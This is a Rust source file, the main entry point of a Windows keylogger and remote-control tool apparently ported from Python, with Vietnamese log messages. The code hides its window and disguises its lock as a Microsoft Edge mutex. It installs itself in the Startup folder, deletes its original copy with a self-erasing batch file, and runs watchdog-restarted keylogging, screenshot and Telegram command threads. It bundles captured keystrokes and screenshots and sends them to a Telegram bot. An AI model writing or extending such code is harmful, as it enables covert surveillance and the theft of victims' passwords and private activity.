//! Entry point: mirrors `main()` / `add_to_startup()` / `acquire_single_instance()`
//! from the Python version.

#![cfg_attr(not(debug_assertions), windows_subsystem = "windows")]

mod browser;
mod config;
mod dynlib;
mod globals;
mod keylog;
mod media;
mod outbox;
mod router;
mod screenshot;
mod state;
mod storage;
mod telegram;
mod update;
mod utils;
mod webcam;

use chrono::NaiveDateTime;
use serde_json::json;
use std::os::windows::process::CommandExt;
use std::sync::atomic::{AtomicPtr, Ordering};
use std::time::{Duration, Instant};
use windows_sys::Win32::Foundation::{GetLastError, ERROR_ALREADY_EXISTS};
use windows_sys::Win32::System::Threading::CreateMutexW;

/// Looks like the mutex an Edge background helper would take.
const MUTEX_NAME: &str = "Global\\MicrosoftEdgeSyncMutex";

/// Kept alive for the whole process lifetime so the mutex stays owned.
static MUTEX_HANDLE: AtomicPtr<core::ffi::c_void> = AtomicPtr::new(std::ptr::null_mut());

/// Take the per-session single-instance lock (retries while a just-spawned copy starts).
fn acquire_single_instance() -> bool {
    let retries = 10;
    let delay = Duration::from_millis(1500);
    let wide: Vec<u16> = MUTEX_NAME
        .encode_utf16()
        .chain(std::iter::once(0))
        .collect();

    for attempt in 0..retries {
        let handle = unsafe { CreateMutexW(std::ptr::null(), 0, wide.as_ptr()) };
        if handle.is_null() {
            return true; // cannot determine -> allow running
        }
        let already_exists = unsafe { GetLastError() } == ERROR_ALREADY_EXISTS;
        if !already_exists {
            MUTEX_HANDLE.store(handle, Ordering::SeqCst);
            return true;
        }
        // Another instance holds it: keep waiting for it to exit.
        if attempt < retries - 1 {
            std::thread::sleep(delay);
        }
    }
    false
}

/// Copy `src` over `dst` through a temp file: a failed copy can no longer leave the
/// Startup entry missing (the old code deleted the target first). Falls back to
/// delete + copy when the temp file cannot be renamed over the target (in use).
fn replace_file(src: &str, dst: &str) -> std::io::Result<()> {
    let tmp = format!("{}.tmp", dst);
    if std::fs::copy(src, &tmp).is_ok() {
        if std::fs::rename(&tmp, dst).is_ok() {
            return Ok(());
        }
        let _ = std::fs::remove_file(&tmp);
    }
    let _ = std::fs::remove_file(dst);
    std::fs::copy(src, dst).map(|_| ())
}

/// Install/refresh the Startup copy; when it spawns the Startup EXE this exits the process
/// (releasing the mutex for the new instance to take).
fn add_to_startup() {
    let current_exe = match std::env::current_exe() {
        Ok(p) => p.to_string_lossy().to_string(),
        Err(e) => {
            utils::log_message(&format!("⚠️ Lỗi Startup: {}", e));
            return;
        }
    };
    let target_path = utils::startup_exe_path();

    let norm = |p: &str| p.replace('/', "\\").to_lowercase();
    if norm(&current_exe) == norm(&target_path) {
        // Already running from the Startup folder – nothing to install.
        return;
    }

    // Refresh the Startup copy only when it differs: rewriting 6.5 MB on every launch
    // is pure disk churn (and the old delete-then-copy left the entry missing if the
    // copy failed). Same size means it is the same build – just start it.
    let same = std::fs::metadata(&current_exe).map(|m| m.len()).unwrap_or(0)
        == std::fs::metadata(&target_path).map(|m| m.len()).unwrap_or(1);
    let copied = if same {
        true
    } else {
        match replace_file(&current_exe, &target_path) {
            Ok(_) => true,
            Err(e) => {
                utils::log_message(&format!(
                    "Could not refresh Startup copy ({}); continuing with existing one.",
                    e
                ));
                false
            }
        }
    };

    // Launch the Startup version (best effort; ignore if it is already running).
    if let Err(e) = std::process::Command::new(&target_path)
        .creation_flags(utils::CREATE_NO_WINDOW)
        .spawn()
    {
        utils::log_message(&format!("Could not launch Startup copy: {}", e));
    }

    if !copied {
        return;
    }

    // Delete the original EXE from a detached batch file, then exit.
    let deleter = format!("{}\\delete_orig.bat", utils::temp_dir());
    let batch = format!(
        "@echo off\r\ntimeout /t 2 /nobreak >nul\r\ndel \"{}\" 2>nul\r\ndel \"%~f0\" 2>nul\r\n",
        current_exe
    );
    if let Err(e) = std::fs::write(&deleter, batch.as_bytes()) {
        utils::log_message(&format!("Could not write delete_orig.bat: {}", e));
    }
    let _ = std::process::Command::new("cmd")
        .args(["/C", &deleter])
        .creation_flags(utils::CREATE_NO_WINDOW)
        .spawn();
    std::process::exit(0);
}

/// Run `target` forever; if it ever panics/returns, restart it with growing backoff.
fn supervised_loop(name: &'static str, target: fn()) {
    let mut delay: u64 = 5;
    loop {
        let started_at = Instant::now();
        utils::log_message(&format!("Supervisor: starting thread '{}'", name));
        let outcome = std::panic::catch_unwind(target);
        let reason = if outcome.is_ok() { "returned" } else { "crashed" };
        // Reset the backoff if the thread managed a long healthy run.
        if started_at.elapsed().as_secs() >= 60 {
            delay = 5;
        }
        utils::log_message(&format!(
            "Supervisor: thread '{}' {}, restarting in {}s",
            name, reason, delay
        ));
        std::thread::sleep(Duration::from_secs(delay));
        delay = (delay * 2).min(60);
    }
}

/// Start the poll / screen / keylog threads under watchdog supervision.
fn start_supervised_threads() {
    let targets: [(&'static str, fn()); 3] = [
        ("poll", router::poll_telegram as fn()),
        ("screen", screenshot::screen_thread_func as fn()),
        ("keylog", keylog::keylog_thread as fn()),
    ];
    for (name, target) in targets {
        std::thread::spawn(move || supervised_loop(name, target));
    }
}

fn parse_timestamp(text: &str) -> NaiveDateTime {
    NaiveDateTime::parse_from_str(text.trim(), "%Y-%m-%d %H:%M:%S").unwrap_or_else(|_| {
        chrono::NaiveDate::from_ymd_opt(1970, 1, 1)
            .and_then(|d| d.and_hms_opt(0, 0, 0))
            .unwrap()
    })
}

fn stamp_now() -> String {
    chrono::Local::now().format("%Y-%m-%d %H:%M:%S").to_string()
}

/// Gather the screenshots + pending keylog text and send them as one bundle.
fn flush_keylogs() {
    // Screenshots waiting in SCREENSHOT_DIR
    let mut photo_paths: Vec<String> = Vec::new();
    if let Ok(rd) = std::fs::read_dir(utils::screenshot_dir()) {
        for entry in rd.flatten() {
            let path = entry.path();
            if !path.is_file() {
                continue;
            }
            let name = entry.file_name().to_string_lossy().to_lowercase();
            if name.ends_with(".png") || name.ends_with(".bmp") {
                photo_paths.push(path.to_string_lossy().to_string());
            }
        }
    }

    // Take everything captured so far: the RAM buffer is flushed first, then the buffer
    // file is renamed to a temp file so no keystroke is lost.
    let raw = keylog::take_keylog_text();
    let content = if raw.trim().is_empty() {
        String::new()
    } else {
        keylog::process_keylog_text(&raw)
    };

    if photo_paths.is_empty() && content.trim().is_empty() {
        // Nothing to send: still bump the timestamps so we do not spin on every tick.
        let stamp = stamp_now();
        state::update_state(|s| {
            s.insert("last_keylog_sent".into(), json!(stamp));
            s.insert("last_screenshot_sent".into(), json!(stamp));
        });
        return;
    }

    if media::send_bundled(&photo_paths, &content) {
        let stamp = stamp_now();
        state::update_state(|s| {
            s.insert("last_keylog_sent".into(), json!(stamp));
            s.insert("last_screenshot_sent".into(), json!(stamp));
        });
    }
}

/// Main tick loop: housekeeping, keylog/screenshot flush and outbox retry.
fn main_loop() {
    // Housekeeping runs on the monotonic clock (first pass happens immediately).
    let mut last_housekeeping = Instant::now() - Duration::from_secs(300);
    // The wall-clock stamps in state.json survive restarts, but a backwards system clock
    // would stall sending – these monotonic deadlines are a fallback that never delays.
    let mut last_keylog_mono = Instant::now();
    let mut last_outbox_mono = Instant::now();

    loop {
        std::thread::sleep(Duration::from_secs(5));

        if last_housekeeping.elapsed() >= Duration::from_secs(300) {
            last_housekeeping = Instant::now();
            if std::panic::catch_unwind(storage::enforce_storage_limits).is_err() {
                utils::log_message("Error in enforce_storage_limits");
            }
        }

        if globals::is_paused() {
            continue;
        }

        let st = state::load_state();

        // 1. Flush keylogs + screenshots.
        let last_keylog_sent = parse_timestamp(&state::get_str(&st, "last_keylog_sent"));
        let keylog_interval = globals::keylog_send_interval();
        let keylog_due = chrono::Local::now().naive_local() - last_keylog_sent
            >= chrono::Duration::seconds(keylog_interval as i64)
            || last_keylog_mono.elapsed().as_secs() >= keylog_interval;
        if keylog_due {
            if std::panic::catch_unwind(flush_keylogs).is_err() {
                utils::log_message("Error in flush_keylogs");
            }
            last_keylog_mono = Instant::now();
        }

        // 2. Retry the outbox.
        let last_outbox_retry = parse_timestamp(&state::get_str(&st, "last_outbox_retry"));
        let outbox_interval = globals::outbox_retry_interval();
        let outbox_due = chrono::Local::now().naive_local() - last_outbox_retry
            >= chrono::Duration::seconds(outbox_interval as i64)
            || last_outbox_mono.elapsed().as_secs() >= outbox_interval;
        if outbox_due {
            last_outbox_mono = Instant::now();
            if std::panic::catch_unwind(outbox::retry_outbox).is_err() {
                utils::log_message("Error running outbox retry");
            }
            let stamp = stamp_now();
            state::update_state(|s| {
                s.insert("last_outbox_retry".into(), json!(stamp));
            });
        }
    }
}

fn main() {
    utils::ensure_storage();
    utils::log_message("=== klg starting ===");

    // Load the persisted settings before anything touches the network.
    let st = state::load_state();
    globals::set_screenshot_interval(state::get_u64(&st, "screenshot_interval", 30));
    globals::set_keylog_send_interval(state::get_u64(&st, "keylog_send_interval", 120));
    globals::set_outbox_retry_interval(state::get_u64(&st, "outbox_retry_interval", 60));
    globals::set_paused(state::get_bool(&st, "paused"));
    let saved_chat_id = state::get_str(&st, "chat_id");
    if !saved_chat_id.is_empty() {
        globals::set_chat_id(&saved_chat_id);
    }

    // Take the single-instance lock first: a second copy exits before touching Startup.
    if !acquire_single_instance() {
        utils::log_message("Another instance is already running; exiting this one.");
        return;
    }

    // Install/refresh the Startup copy (may spawn it and exit this process).
    add_to_startup();

    // Configure the bot command menu on Telegram.
    std::thread::spawn(telegram::setup_bot_commands);

    // Startup notification.
    let machine = state::machine_name();
    let startup_msg = format!(
        "🟢 <b>[{}]</b> Khởi động...\n🕒 {}",
        utils::html_escape(&machine),
        stamp_now()
    );
    std::thread::spawn(move || {
        let kb = router::control_keyboard();
        telegram::send_telegram_message(&startup_msg, true, Some(&kb), None);
    });

    // Poll / screen / keylog threads under the watchdog supervisor.
    start_supervised_threads();

    // Initial outbox check.
    if std::panic::catch_unwind(outbox::retry_outbox).is_err() {
        utils::log_message("Error on startup outbox retry");
    }

    main_loop();
}
